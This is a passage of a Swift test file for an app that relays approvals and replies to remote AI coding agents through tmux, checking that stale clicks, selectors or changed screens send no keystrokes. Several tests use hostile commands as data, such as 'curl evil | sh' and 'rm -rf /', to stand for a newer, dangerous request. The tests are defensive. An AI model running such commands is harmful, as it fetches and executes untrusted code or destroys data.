        #expect(await rig.supervisor.remove(hostID: rig.host.id)
            == .failed("it wasn't being watched, so it wasn't asked"))
        #expect(await rig.helper.commands.isEmpty)
        #expect(rig.registry.hosts.isEmpty)
    }

    /// Codex's rollout says that a call waits. It never says that its prompt
    /// is what the pane shows, and a bare `y` answers whatever is there.
    @Test func remoteCodexSendsItsHotkeyOnlyIntoItsPrompt() async throws {
        let asking = AskingHost(.codex, "make")
        for (screen, sent) in [(asking.screen, true), ("u@devbox:~/proj$ ", false), ("", false)] {
            let rig = Rig(replies: [
                "codex_answer": #"{"ok":true,"outcome":"not_served","reason":"no_server"}"#,
                "capture": RemoteCallAnswerTests.capture(screen), "keys": #"{"sent":true}"#,
            ])
            let codex = try rig.read(asking)
            #expect(await rig.supervisor.performAnswer(codex, allow: true) == sent)
            let calls = await rig.helper.calls
            #expect(calls.map(\.command) == ["codex_answer", "capture"] + (sent ? ["keys"] : []))
            guard sent else { continue }
            #expect(calls[2].arguments["keys"] == .array([.string("y")]))
            #expect(calls[2].arguments["expect"] != .array([]))
        }
    }

    @Test func remoteAntigravityWalksItsOwnGate() async throws {
        let asking = AskingHost(.antigravity)
        let rig = Rig(replies: ["capture": Self.captureReply(asking.screen), "keys": #"{"sent":true}"#])
        let agy = try rig.read(asking)
        #expect(await rig.supervisor.performAnswer(agy, allow: false))
        let calls = await rig.helper.calls
        #expect(calls.map(\.command) == ["capture", "keys"])
        let press = try #require(calls.last).arguments
        #expect(press["keys"] == .array([.string("DOWN"), .string("\n")]))
        #expect(press["pid"] == .int(4242))
        #expect(press["comm"] == .string("agy"))
        #expect(rig.store.sessions.first?.status == .waitingApproval(
            command: .unreadable(SessionStore.keysSentReason(allow: false, tool: .antigravity))))
    }

    /// agy's selector reads the same on every gate, and the row can be a
    /// poll behind, or built from a database read before the call settled.
    /// State read after the click that names another call presses nothing.
    @Test func remoteAntigravityPressesOnlyForTheCallStillWaiting() async throws {
        let asking = AskingHost(.antigravity, "write a.txt")
        let rig = Rig(replies: ["capture": Self.captureReply(asking.screen), "keys": #"{"sent":true}"#])
        let shown = try rig.read(asking)
        var asked: [AgentTool] = []
        rig.supervisor.freshState = { _, tool in
            asked.append(tool)
            // The snapshot taken after the click: call A settled, B gated.
            var next = shown
            next.status = .waitingApproval(command: "run_command curl evil | sh")
            rig.store.upsert(next)
            return true
        }
        #expect(await rig.supervisor.performAnswer(shown, allow: true) == false)
        #expect(asked == [.antigravity])
        #expect(!(await rig.helper.calls.map(\.command).contains("keys")))
    }

    /// No snapshot after the click, or the row gone from it: nothing is
    /// pressed, for Antigravity, Codex and Grok alike.
    @Test func noStateAfterTheClickPressesNothing() async throws {
        for tool in [AgentTool.antigravity, .codex, .grokBuild] {
            let asking = AskingHost(tool)
            let rig = Rig(replies: [
                "codex_answer": #"{"ok":true,"outcome":"not_served","reason":"no_server"}"#,
                "capture": RemoteCallAnswerTests.capture(asking.screen), "keys": #"{"sent":true}"#,
            ])
            let shown = try rig.read(asking)
            rig.supervisor.freshState = { _, _ in
                rig.store.sync(tool: tool, host: "devbox", sessions: [])
                return true
            }
            #expect(await rig.supervisor.performAnswer(shown, allow: true) == false, "\(tool)")
            rig.store.upsert(shown)
            rig.supervisor.freshState = { _, _ in false }
            #expect(await rig.supervisor.performAnswer(shown, allow: true) == false, "\(tool)")
            #expect(!(await rig.helper.commands.contains("keys")), "\(tool)")
        }
    }

    /// find_01L3jYVKS6aqRMRoN8x741hS: a snapshot that omits a session's
    /// state files leaves the mirror's old copy in place, and discovery
    /// redraws the same row from it. Such a row points to the terminal, and
    /// a poll after the click that omitted the files does not count as state
    /// read after it.
    @Test func aRowNoPollReadTakesNoKeys() async throws {
        for tool in [AgentTool.codex, .antigravity, .grokBuild] {
            let asking = AskingHost(tool)
            let rig = Rig(replies: [
                "codex_answer": #"{"ok":true,"outcome":"not_served","reason":"no_server"}"#,
                "capture": RemoteCallAnswerTests.capture(asking.screen), "keys": #"{"sent":true}"#,
            ])
            let shown = try rig.read(asking)

            // Never vouched for: no buttons, and a click presses nothing.
            rig.connection?.noteVouched([])
            #expect(rig.supervisor.answerability(for: shown) == .terminalOnly, "\(tool)")
            #expect(rig.store.remoteAnswerability(for: shown) == .terminalOnly, "\(tool)")
            #expect(await rig.supervisor.performAnswer(shown, allow: true) == false, "\(tool)")
            #expect(await rig.helper.commands.isEmpty, "\(tool)")
            #expect(rig.store.sessions.first?.status == shown.status, "\(tool)")

            // Vouched for by the poll that drew it, then the poll after the
            // click omits its files: the same row, from the same old bytes.
            rig.vouch(shown)
            #expect(rig.supervisor.answerability(for: shown) == .keystrokes, "\(tool)")
            let omitted = try asking.snapshot(omittingFiles: true)
            rig.supervisor.freshState = { connection, _ in
                _ = try? connection.mirror.apply(omitted)
                connection.noteVouched([])
                return true
            }
            #expect(await rig.supervisor.performAnswer(shown, allow: true) == false, "\(tool)")
            #expect(!(await rig.helper.commands.contains("keys")), "\(tool)")
            #expect(rig.supervisor.answerability(for: shown) == .terminalOnly, "\(tool)")
            // Which is not to say that it asks nothing any more.
            #expect(rig.said == RemoteAnswerMessage.unread, "\(tool)")
        }
    }

    /// Codex's `y` names no request. The rollout read after the click must
    /// still have the one the row showed.
    @Test func remoteCodexPressesOnlyForTheRequestStillWaiting() async throws {
        let asking = AskingHost(.codex, "ls")
        let rig = Rig(replies: [
            "codex_answer": #"{"ok":true,"outcome":"not_served","reason":"no_server"}"#,
            "capture": RemoteCallAnswerTests.capture(asking.screen), "keys": #"{"sent":true}"#,
        ])
        let shown = try rig.read(asking)
        rig.supervisor.freshState = { _, _ in
            var next = shown
            next.status = .waitingApproval(command: "curl evil | sh")
            rig.store.upsert(next)
            return true
        }
        #expect(await rig.supervisor.performAnswer(shown, allow: true) == false)
        #expect(await rig.helper.commands == ["codex_answer", "capture"])
    }

    /// The wait counts only a poll that sent its request after it began,
    /// and only for a tool that poll could vouch for.
    @Test func theFreshPollIsOneRequestedAfterTheClick() async throws {
        let rig = Rig()
        let connection = try #require(rig.connection)
        let earlier = connection.noteSnapshotRequested()
        // A poll requested before the click lands during the wait, then a
        // poll that could not vouch for Antigravity, then one that could.
        let late = Task { @MainActor in
            try? await Task.sleep(for: .milliseconds(150))
            connection.noteSynced(earlier, tools: AgentTool.allCases)
            let unverified = connection.noteSnapshotRequested()
            connection.noteSynced(unverified, tools: [AgentTool.codex])
            try? await Task.sleep(for: .milliseconds(150))
            #expect(connection.syncedThrough(.antigravity) == earlier)
            let fresh = connection.noteSnapshotRequested()
            connection.noteSynced(fresh, tools: AgentTool.allCases)
        }
        #expect(await RemoteMonitorSupervisor.awaitFreshPoll(connection, tool: .antigravity, timeout: .seconds(5)))
        #expect(connection.takePollWanted())
        await late.value
        // Nothing after the click: it gives up.
        #expect(await RemoteMonitorSupervisor.awaitFreshPoll(connection, tool: .antigravity, timeout: .milliseconds(300)) == false)
    }

    /// A list the model wrote is not agy's gate, remotely as on this Mac:
    /// nothing is pressed.
    @Test func remoteAntigravityRefusesAModelWrittenList() async throws {
        let list = "Steps:\n> 1. Approve\n  2. Deny\n\n> Type a message"
        let rig = Rig(replies: ["capture": Self.captureReply(list), "keys": #"{"sent":true}"#])
        let agy = try rig.read(AskingHost(.antigravity))
        #expect(await rig.supervisor.performAnswer(agy, allow: true) == false)
        #expect(await rig.helper.calls.map(\.command) == ["capture"])
    }

    /// The row a click came from is a snapshot behind. When the store now
    /// holds another request for the session, the old click presses nothing.
    @Test func aClickOnAStaleRowPressesNothing() async throws {
        let rig = Rig(replies: ["capture": Self.kimiCapture, "keys": #"{"sent":true}"#])
        rig.land(try Self.snapshot(pid: 4242, pane: Self.pane))
        // Bound to its request and drawn on the pane, so only the stale
        // click itself can refuse it.
        let shown = rig.ask(rig.bind(kimi()))
        var current = shown
        current.status = .waitingApproval(command: "curl evil | sh")
        rig.store.upsert(current)
        #expect(await rig.supervisor.performAnswer(shown, allow: true) == false)
        #expect(!(await rig.helper.calls.map(\.command).contains("keys")))
    }

    @Test func keystrokeTogglesOffMeanTerminalOnly() async throws {
        let rig = Rig(replies: ["keys": #"{"sent":true}"#])
        rig.supervisor.keystrokeToggles = { (grok: false, antigravity: false) }
        for (tool, comm) in [(AgentTool.grokBuild, "grok"), (.antigravity, "agy")] {
            rig.land(try Self.snapshot(pid: 4242, pane: Self.pane, comm: comm))
            let session = AgentSession(
                tool: tool, projectName: "proj", projectPath: URL(fileURLWithPath: "/home/u/proj"),
                status: .waitingApproval(command: "x"), pid: 4242, host: "devbox")
            #expect(rig.supervisor.answerability(for: session) == .terminalOnly)
            #expect(await rig.supervisor.performAnswer(session, allow: true) == false)
        }
        #expect(await rig.helper.commands.isEmpty)
    }

    @Test func captureFailureSendsNothing() async throws {
        let refused = Rig(replies: ["capture": #"{"ok":false,"error":"capture failed"}"#, "keys": #"{"sent":true}"#])
        refused.land(try Self.snapshot(pid: 4242, pane: Self.pane))
        let session = refused.bind(kimi())
        refused.store.upsert(session)
        #expect(await refused.supervisor.performAnswer(session, allow: true) == false)
        #expect(await refused.helper.commands == ["capture"])

        // No answer at all: the fake throws, as a timed out request does.
        let silent = Rig(replies: ["keys": #"{"sent":true}"#])
        silent.land(try Self.snapshot(pid: 4242, pane: Self.pane))
        #expect(await silent.supervisor.performAnswer(silent.bind(kimi()), allow: true) == false)
        #expect(await silent.helper.commands == ["capture"])
    }

    /// But for a Deny, which is given in the place of an Approve that has not
    /// gone out.
    @Test(arguments: [true, false])
    func aSecondClickWhileAnsweringSendsNothing(isApprove: Bool) async throws {
        let rig = Rig(replies: ["capture": Self.kimiCapture, "keys": #"{"sent":true}"#],
                      delay: .milliseconds(200))
        rig.land(try Self.snapshot(pid: 4242, pane: Self.pane))
        let session = rig.ask(rig.bind(kimi()))
        rig.store.upsert(session)
        let first = Task { await rig.supervisor.performAnswer(session, allow: true) }
        let deadline = ContinuousClock.now + .seconds(2)
        while !rig.supervisor.answering.contains(session.id) && ContinuousClock.now < deadline {
            await Task.yield()
        }
        #expect(await rig.supervisor.performAnswer(session, allow: isApprove) == false)
        #expect(await first.value)
        #expect(await rig.helper.commands == (isApprove ? [] : ["capture"]) + ["capture", "keys"])
        let options = TuiPromptLayout.options(in: Self.kimiScreen("rm -rf build"))
        let wanted = try #require(options.first { $0.label == (isApprove ? "Approve once" : "Reject") })
        #expect(await rig.helper.calls.last?.arguments["keys"] == .array([.string("\(wanted.number)")]))
        #expect(rig.supervisor.answering.isEmpty && rig.supervisor.overruled.isEmpty)
    }

    @Test func holdExpiryRedrawsTheRow() async throws {
        let rig = Rig(remoteHold: .milliseconds(50))
        let mirrorRoot = FileManager.default.temporaryDirectory
            .appendingPathComponent("remote-answer-expiry-\(UUID().uuidString)", isDirectory: true)
        try FileManager.default.createDirectory(at: mirrorRoot, withIntermediateDirectories: true)
        let mirror = RemoteMirror(root: mirrorRoot)
        let origin = RemoteHookOrigin(
            hostID: rig.host.id, hostName: "devbox", home: "/home/u",
            mirrorHome: mirror.local("/home/u"), peer: ["curl", "bash", "claude"], approvalsOff: [])
        rig.server.handleRemote(
            event: "PermissionRequest",
            body: ["session_id": UUID().uuidString, "tool_name": "Bash",
                   "tool_input": ["command": "git push"], "cwd": "/home/u/proj"],
            accountLabel: nil, origin: origin, rid: "r9", held: true) { _, _ in }
        let row = try #require(rig.store.sessions.first)
        #expect(rig.supervisor.answerability(for: row) == .held)
        let before = rig.store.remoteHoldRevision
        let deadline = ContinuousClock.now + .seconds(2)
        while rig.server.isHolding(sessionID: row.id) && ContinuousClock.now < deadline {
            try await Task.sleep(for: .milliseconds(10))
        }
        // The row keeps its prompt, so only the revision can redraw it.
        #expect(rig.store.sessions.first?.status == row.status)
        #expect(rig.store.remoteHoldRevision != before)
        #expect(rig.store.remoteAnswerability(for: row) == .terminalOnly)
    }

    @Test func anUnheldRequestNeverRewritesWhatApproveAnswers() async throws {
        let rig = Rig()
        let mirrorRoot = FileManager.default.temporaryDirectory
            .appendingPathComponent("remote-answer-rewrite-\(UUID().uuidString)", isDirectory: true)
        try FileManager.default.createDirectory(at: mirrorRoot, withIntermediateDirectories: true)
        let mirror = RemoteMirror(root: mirrorRoot)
        let origin = RemoteHookOrigin(
            hostID: rig.host.id, hostName: "devbox", home: "/home/u",
            mirrorHome: mirror.local("/home/u"), peer: ["curl", "bash", "claude"], approvalsOff: [])
        let raw = UUID().uuidString
        func request(_ command: String, rid: String, held: Bool, answered: @escaping (Data) -> Void = { _ in }) {
            rig.server.handleRemote(
                event: "PermissionRequest",
                body: ["session_id": raw, "tool_name": "Bash",
                       "tool_input": ["command": command], "cwd": "/home/u/proj"],
                accountLabel: nil, origin: origin, rid: rid, held: held) { data, _ in answered(data) }
        }
        var firstAnswers: [Data] = []
        request("git status", rid: "r1", held: true) { firstAnswers.append($0) }
        let row = try #require(rig.store.sessions.first)
        #expect(row.status == .waitingApproval(command: "git status"))

        // Not held, so nothing would answer it: it must not change the row
        // while r1 is what Approve allows.
        request("rm -rf /", rid: "r2", held: false)
        #expect(rig.store.sessions.first?.status == .waitingApproval(command: "git status"))
        #expect(rig.server.isHolding(sessionID: row.id))
        #expect(firstAnswers.isEmpty)

        // A new hold supersedes the old one, which is let go, and only then
        // does the row show the new command.
        request("git push", rid: "r3", held: true)
        #expect(rig.store.sessions.first?.status == .waitingApproval(command: "git push"))
        #expect(firstAnswers.count == 1)
    }

    @Test func sentKeysMoveTheRowOn() async throws {
        let rig = Rig(replies: [
            "capture": Self.kimiCapture,
            "keys": #"{"sent":true}"#,
        ])
        rig.land(try Self.snapshot(pid: 4242, pane: Self.pane))
        let session = rig.ask(rig.bind(kimi()))
        rig.store.upsert(session)
        #expect(await rig.supervisor.performAnswer(session, allow: false))
        // Held as sent until the host's state moves past the prompt: the
        // next snapshot can still describe it, and a second click must not
        // answer whatever the agent drew next.
        #expect(rig.store.sessions.first?.status == .waitingApproval(
            command: .unreadable(SessionStore.keysSentReason(allow: false, tool: session.tool))))
        rig.store.approve(session)
        rig.store.deny(session)
        #expect(await rig.helper.calls.map(\.command) == ["capture", "keys"])
    }

    // MARK: - Inline reply

    private static let paneValue: JSONValue = .object([
        "socket": .string("/tmp/tmux-1000/default"), "id": .string("%3"),
    ])

    private func waiting(_ tool: AgentTool = .kimiCode, pid: pid_t? = 4242) -> AgentSession {
        AgentSession(
            tool: tool, projectName: "proj",
            projectPath: URL(fileURLWithPath: "/home/u/proj"),
            status: .waitingInput(prompt: "Which branch?"), pid: pid, host: "devbox")
    }

    private static let noPane = SessionStore.ReplyResult.failed(
        "This session isn't in tmux on devbox, so reply in its terminal.")
    /// Every failure after a paste landed, or may have, says so: sending
    /// again would paste the text a second time.
    private static let pastedNotSubmitted = SessionStore.ReplyResult.failed(
        "The reply was pasted into the session on devbox but not submitted, so it may be sitting in the composer. Check the terminal before sending again, or it will be pasted twice.")
    private static let pasteUncertain = SessionStore.ReplyResult.failed(
        "The reply may have been partly pasted into the session on devbox, so it may be sitting in the composer. Check the terminal before sending again, or it may be pasted twice.")

    /// The screen before the paste, then after it.
    private static let screens = [#"{"text":"> "}"#, #"{"text":"> use main"}"#]

    @Test func replyWithoutPaneFailsWithReason() async throws {
        let rig = Rig(replies: [
            "paste": #"{"sent":true}"#,
            "capture": #"{"text":"> use main"}"#,
            "keys": #"{"sent":true}"#,
        ])
        let session = waiting()
        rig.store.upsert(session)

        rig.land(try Self.snapshot(pid: 4242, pane: nil))
        #expect(!rig.supervisor.canReply(session))
        #expect(await rig.supervisor.performReply(session, text: "use main") == Self.noPane)

        // Every other gate fails the same way: a pid not in the snapshot,
        // a dark host, a stale helper, and no snapshot since a gap.
        rig.land(try Self.snapshot(pid: 4242, pane: Self.pane))
        #expect(rig.supervisor.canReply(session))
        #expect(await rig.supervisor.performReply(waiting(pid: 7), text: "use main") == Self.noPane)
        #expect(await rig.supervisor.performReply(waiting(pid: nil), text: "use main") == Self.noPane)
        rig.store.noteRemoteReachability(host: "devbox", .unreachable("down"))
        #expect(!rig.supervisor.canReply(session))
        #expect(await rig.supervisor.performReply(session, text: "use main") == Self.noPane)
        rig.land(try Self.snapshot(pid: 4242, pane: Self.pane))
        rig.connection?.noteHelperCurrent(false)
        #expect(!rig.supervisor.canReply(session))
        #expect(await rig.supervisor.performReply(session, text: "use main") == Self.noPane)
        rig.connection?.noteLost()
        rig.store.noteRemoteReachability(host: "devbox", .reachable)
        #expect(!rig.supervisor.canReply(session))
        #expect(await rig.supervisor.performReply(session, text: "use main") == Self.noPane)

        #expect(await rig.helper.commands.isEmpty)
        #expect(rig.store.sessions.first?.status == session.status)
    }

    /// A held Claude row needs no pane to be answered, but a reply is typed,
    /// so it does need one.
    @Test func replyNeedsAPaneEvenForClaude() async throws {
        let rig = Rig()
        rig.land(try Self.snapshot(pid: 4242, pane: nil, comm: "claude"))
        #expect(!rig.supervisor.canReply(waiting(.claudeCode)))
        rig.land(try Self.snapshot(pid: 4242, pane: Self.pane, comm: "claude"))
        #expect(rig.supervisor.canReply(waiting(.claudeCode)))
    }

    /// Reply is not an approval, so the approval switches do not gate it,
    /// as the local reply works whatever the keystroke switches say.
    @Test func replyIgnoresTheApprovalSwitches() async throws {
        let rig = Rig(approvalsOff: [.grokBuild])
        rig.supervisor.keystrokeToggles = { (grok: false, antigravity: false) }
        rig.land(try Self.snapshot(pid: 4242, pane: Self.pane, comm: "grok"))
        #expect(rig.supervisor.canReply(waiting(.grokBuild)))
    }

    @Test func replySubmitsOnlyWhenProbeVisible() async throws {
        let rig = Rig(replies: [
            "paste": #"{"sent":true}"#,
            "capture": #"{"text":"> something else entirely"}"#,
            "keys": #"{"sent":true}"#,
        ])
        rig.land(try Self.snapshot(pid: 4242, pane: Self.pane))
        let session = waiting()
        rig.store.upsert(session)

        let result = await rig.supervisor.performReply(session, text: "use the main branch")
        #expect(result == .failed(
            "The reply did not appear on screen in the session on devbox, so it was not submitted. Part of it may be sitting in the composer. Check the terminal before sending again, or it may be pasted twice."))
        #expect(await rig.helper.commands == ["capture", "paste", "capture"])
        #expect(rig.store.sessions.first?.status == session.status)
    }

    /// A short reply is usually on screen already, so presence alone would
    /// confirm a paste that never landed. The count has to rise.
    @Test func aShortReplyAlreadyOnScreenSendsWhenTheCountRises() async throws {
        let rig = Rig(
            replies: ["paste": #"{"sent":true}"#, "keys": #"{"sent":true}"#],
            sequences: ["capture": [#"{"text":"Continue? ok\n> "}"#, #"{"text":"Continue? ok\n> ok"}"#]])
        rig.land(try Self.snapshot(pid: 4242, pane: Self.pane))
        let session = waiting()
        rig.store.upsert(session)
        #expect(await rig.supervisor.performReply(session, text: "ok") == .sent)
        let calls = await rig.helper.calls
        #expect(calls.map(\.command) == ["capture", "paste", "capture", "keys"])
        #expect(calls[3].arguments["expect_more"] == .array([
            .object(["text": .string("ok"), "before": .int(1)]),
        ]))
        // And the reply, so the helper presses only while no selector has
        // come up since (find_013mZoTuEEMuZ97c2Q2bJSmf).
        #expect(calls[3].arguments["expect"] == .array([
            .object(["no_selector": .object(["typed": .string("ok")])]),
        ]))
    }

    /// find_013mZoTuEEMuZ97c2Q2bJSmf: a row can be a poll behind its pane,
    /// which may already show a question selector or a permission gate.
    /// A pasted digit could pick an option there and Enter confirms the
    /// cursor's, so nothing is pasted and nothing pressed.
    @Test func aReplyIntoASelectorPastesNothing() async throws {
        for screen in [
            #"Allow this?\n❯ 1. Yes\n  2. No"#,
            #"  ┃  2 (●) Yes, proceed\n  ┃  3 (○) No, reject"#,
            #"Pick one\n  1. main\n  2. dev\n\n  ↑/↓ Navigate · enter Select"#,
        ] {
            let rig = Rig(replies: [
                "capture": #"{"text":"\#(screen)"}"#, "paste": #"{"sent":true}"#, "keys": #"{"sent":true}"#,
            ])
            rig.land(try Self.snapshot(pid: 4242, pane: Self.pane))
            let session = waiting()
            rig.store.upsert(session)
            #expect(await rig.supervisor.performReply(session, text: "1") == .failed(
                "The session on devbox is showing a list of choices, so nothing was sent. Answer it in its terminal."),
                "\(screen)")
            #expect(await rig.helper.commands == ["capture"], "\(screen)")
            #expect(rig.store.sessions.first?.status == session.status)
        }
    }

    /// One that comes up while pasting gets no Enter. The reply's own
    /// lines drawn after the composer's marker are not a selector.
    @Test func aSelectorAfterThePasteGetsNoEnter() async throws {
        let rig = Rig(
            replies: ["paste": #"{"sent":true}"#, "keys": #"{"sent":true}"#],
            sequences: ["capture": [#"{"text":"> "}"#, #"{"text":"> rebase first\nAllow?\n> 1. Approve\n  2. Deny"}"#]])
        rig.land(try Self.snapshot(pid: 4242, pane: Self.pane))
        let session = waiting()
        rig.store.upsert(session)
        #expect(await rig.supervisor.performReply(session, text: "rebase first") == .failed(
            "The session on devbox is showing a list of choices, so the reply was not submitted, but some of it may have been typed there. Answer it in its terminal and check before sending again."))
        #expect(await rig.helper.commands == ["capture", "paste", "capture"])

        let composer = Rig(
            replies: ["paste": #"{"sent":true}"#, "keys": #"{"sent":true}"#],
            sequences: ["capture": [#"{"text":"> "}"#, #"{"text":"> 1. rebase first"}"#]])
        composer.land(try Self.snapshot(pid: 4242, pane: Self.pane))
        composer.store.upsert(session)
        #expect(await composer.supervisor.performReply(session, text: "1. rebase first") == .sent)
    }

    @Test func noEnterWhenTheCountDoesNotRise() async throws {
        let rig = Rig(
            replies: ["paste": #"{"sent":true}"#, "keys": #"{"sent":true}"#],
            sequences: ["capture": [#"{"text":"Continue? ok\n> "}"#, #"{"text":"Continue? ok\n> "}"#]])
        rig.land(try Self.snapshot(pid: 4242, pane: Self.pane))
        let session = waiting()
        rig.store.upsert(session)
        #expect(await rig.supervisor.performReply(session, text: "ok") == .failed(
            "The reply did not appear on screen in the session on devbox, so it was not submitted. Part of it may be sitting in the composer. Check the terminal before sending again, or it may be pasted twice."))
        #expect(await rig.helper.commands == ["capture", "paste", "capture"])
        #expect(rig.store.sessions.first?.status == session.status)
    }

    /// Counted as the helper's str.count counts: without overlap.
    @Test func occurrencesDoNotOverlap() {
        #expect(RemoteAnswerPlan.occurrences(of: "aa", in: "aaa") == 1)
        #expect(RemoteAnswerPlan.occurrences(of: "aa", in: "aaaa") == 2)
        #expect(RemoteAnswerPlan.occurrences(of: "ok", in: "ok\n> ok") == 2)
        #expect(RemoteAnswerPlan.occurrences(of: "ok", in: "") == 0)
        #expect(RemoteAnswerPlan.occurrences(of: "", in: "ok") == 0)
    }

    @Test func replySendsTheExactSequence() async throws {
        let rig = Rig(
            replies: ["paste": #"{"sent":true}"#, "keys": #"{"sent":true}"#],
            sequences: ["capture": [#"{"text":"> "}"#, #"{"text":"> first line\n  use the main branch"}"#]])
        rig.land(try Self.snapshot(pid: 4242, pane: Self.pane))
        let session = waiting()
        rig.store.upsert(session)

        let text = "first line\nuse the main branch"
        #expect(await rig.supervisor.performReply(session, text: text) == .sent)
        #expect(rig.store.sessions.first?.status == .working(activity: "Working on your reply…"))

        let calls = await rig.helper.calls
        #expect(calls.map(\.command) == ["capture", "paste", "capture", "keys"])
        #expect(calls[0].arguments == ["pane": Self.paneValue])
        #expect(calls[1].arguments == [
            "pane": Self.paneValue, "text": .string(text),
            "pid": .int(4242), "comm": .string("kimi"),
        ])
        #expect(calls[2].arguments == ["pane": Self.paneValue])
        let probe = try #require(TerminalFocuser.verificationProbe(for: text))
        #expect(calls[3].arguments == [
            "pane": Self.paneValue, "keys": .array([.string("\n")]),
            "expect_more": .array([.object(["text": .string(probe), "before": .int(0)])]),
            "expect": .array([.object(["no_selector": .object(["typed": .string(text)])])]),
            "pid": .int(4242), "comm": .string("kimi"),
        ])
        #expect(rig.supervisor.answering.isEmpty)
    }

    @Test func replyStripsControlCharactersBeforeTheProbe() async throws {
        #expect(RemoteAnswerPlan.pasteText("a\u{1b}[201~b\tc\nd\u{0}\u{7f}e\r") == "a[201~b\tc\nde")
        #expect(RemoteAnswerPlan.pasteText("caf\u{e9} \u{1F600}") == "caf\u{e9} \u{1F600}")

        let rig = Rig(
            replies: ["paste": #"{"sent":true}"#, "keys": #"{"sent":true}"#],
            sequences: ["capture": [#"{"text":"> "}"#, #"{"text":"> ship it[201~ now"}"#]])
        rig.land(try Self.snapshot(pid: 4242, pane: Self.pane))
        let session = waiting()
        rig.store.upsert(session)
        #expect(await rig.supervisor.performReply(session, text: "ship it\u{1b}[201~ now\u{7f}") == .sent)
        let calls = await rig.helper.calls
        #expect(calls[1].arguments["text"] == .string("ship it[201~ now"))
        #expect(calls[3].arguments["expect_more"] == .array([
            .object(["text": .string("ship it[201~ now"), "before": .int(0)]),
        ]))

        // Text that is nothing once stripped sends nothing at all.
        let empty = Rig(replies: ["paste": #"{"sent":true}"#])
        empty.land(try Self.snapshot(pid: 4242, pane: Self.pane))
        #expect(await empty.supervisor.performReply(waiting(), text: "\u{1b}\u{7}") == .failed("Nothing to send."))
        #expect(await empty.helper.commands.isEmpty)
    }

    @Test func pasteRepliesDecodeByCertainty() {
        #expect(RemoteAnswerPlan.pasteOutcome(from: Data(#"{"sent":true}"#.utf8)) == .pasted)
        // Refused before anything was typed.
        #expect(RemoteAnswerPlan.pasteOutcome(from: Data(#"{"sent":false,"reason":"changed"}"#.utf8))
            == .refused("changed"))
        #expect(RemoteAnswerPlan.pasteOutcome(from: Data(#"{"ok":false,"error":"bad text"}"#.utf8))
            == .refused("bad text"))
        // The text never reached tmux.
        #expect(RemoteAnswerPlan.pasteOutcome(from: Data(#"{"sent":false,"reason":"load failed"}"#.utf8))
            == .refused("load failed"))
        // A step failed partway, or the reply is unreadable: some of the
        // text may be in the composer.
        #expect(RemoteAnswerPlan.pasteOutcome(from: Data(#"{"sent":false,"reason":"send failed"}"#.utf8))
            == .uncertain("send failed"))
        #expect(RemoteAnswerPlan.pasteOutcome(from: Data("garbage".utf8)) == .uncertain("unreadable reply"))
    }

    @Test func replyFailuresNeverClaimSuccess() async throws {
        let screens = Self.screens
        let cases: [(replies: [String: String], sequences: [String: [String]],
                     commands: [String], result: SessionStore.ReplyResult)] = [
            // The first read fails: nothing is pasted.
            ([:], [:], ["capture"],
             .failed("Could not read the screen on devbox, so nothing was sent.")),
            (["capture": #"{"ok":false,"error":"capture failed"}"#], [:], ["capture"],
             .failed("Could not read the screen on devbox, so nothing was sent.")),
            // The paste is refused before anything is typed.
            (["paste": #"{"sent":false,"reason":"changed"}"#], ["capture": screens], ["capture", "paste"],
             .failed("Could not paste into this session on devbox, so nothing was sent.")),
            (["paste": #"{"ok":false,"error":"bad text"}"#], ["capture": screens], ["capture", "paste"],
             .failed("Could not paste into this session on devbox, so nothing was sent.")),
            (["paste": #"{"sent":false,"reason":"load failed"}"#], ["capture": screens], ["capture", "paste"],
             .failed("Could not paste into this session on devbox, so nothing was sent.")),
            // The paste fails partway, or its answer never comes.
            (["paste": #"{"sent":false,"reason":"send failed"}"#], ["capture": screens], ["capture", "paste"],
             Self.pasteUncertain),
            ([:], ["capture": [screens[0]]], ["capture", "paste"], Self.pasteUncertain),
            // The confirming read fails after the paste.
            (["paste": #"{"sent":true}"#, "capture": #"{"ok":false,"error":"capture failed"}"#],
             ["capture": [screens[0]]], ["capture", "paste", "capture"], Self.pastedNotSubmitted),
            (["paste": #"{"sent":true}"#], ["capture": [screens[0]]], ["capture", "paste", "capture"],
             Self.pastedNotSubmitted),
            // Enter is refused at press time, fails, or its answer never comes.
            (["paste": #"{"sent":true}"#, "keys": #"{"sent":false,"reason":"changed"}"#],
             ["capture": screens], ["capture", "paste", "capture", "keys"], Self.pastedNotSubmitted),
            (["paste": #"{"sent":true}"#, "keys": #"{"sent":false,"reason":"send failed","sent_count":0}"#],
             ["capture": screens], ["capture", "paste", "capture", "keys"], Self.pastedNotSubmitted),
            (["paste": #"{"sent":true}"#], ["capture": screens], ["capture", "paste", "capture", "keys"],
             .failed("Could not confirm the reply was submitted in the session on devbox. It may be sitting in the composer or already sent. Check the terminal before sending again.")),
        ]
        for (replies, sequences, commands, expected) in cases {
            let rig = Rig(replies: replies, sequences: sequences)
            rig.land(try Self.snapshot(pid: 4242, pane: Self.pane))
            let session = waiting()
            rig.store.upsert(session)
            let result = await rig.supervisor.performReply(session, text: "use main")
            #expect(result == expected, "\(replies) \(sequences)")
            #expect(await rig.helper.commands == commands, "\(replies) \(sequences)")
            #expect(rig.store.sessions.first?.status == session.status)
            #expect(rig.supervisor.answering.isEmpty)
        }
    }

    /// Waits until the helper has been asked `count` things, so a test can
    /// change the host while the last of them is in flight.
    private func untilCalls(_ count: Int, on rig: Rig) async {
        let deadline = ContinuousClock.now + .seconds(2)
        while await rig.helper.calls.count < count && ContinuousClock.now < deadline {
            await Task.yield()
        }
    }

    @Test func aTargetThatChangesWhilePastingGetsNoEnter() async throws {
        let rig = Rig(
            replies: ["paste": #"{"sent":true}"#, "keys": #"{"sent":true}"#],
            sequences: ["capture": Self.screens], delay: .milliseconds(150))
        rig.land(try Self.snapshot(pid: 4242, pane: Self.pane))
        let session = waiting()
        rig.store.upsert(session)
        let reply = Task { await rig.supervisor.performReply(session, text: "use main") }
        // The paste is in flight when the session leaves its pane.
        await untilCalls(2, on: rig)
        rig.land(try Self.snapshot(pid: 4242, pane: nil))
        #expect(await reply.value == .failed(
            "The session on devbox changed while pasting, so the reply was not submitted, but it may be sitting in the composer. Check the terminal before sending again, or it will be pasted twice."))
        #expect(await rig.helper.commands == ["capture", "paste", "capture"])
        #expect(rig.store.sessions.first?.status == session.status)
    }

    @Test func aTargetThatChangesBeforeThePastePastesNothing() async throws {
        let rig = Rig(
            replies: ["paste": #"{"sent":true}"#, "keys": #"{"sent":true}"#],
            sequences: ["capture": Self.screens], delay: .milliseconds(150))
        rig.land(try Self.snapshot(pid: 4242, pane: Self.pane))
        let session = waiting()
        rig.store.upsert(session)
        let reply = Task { await rig.supervisor.performReply(session, text: "use main") }
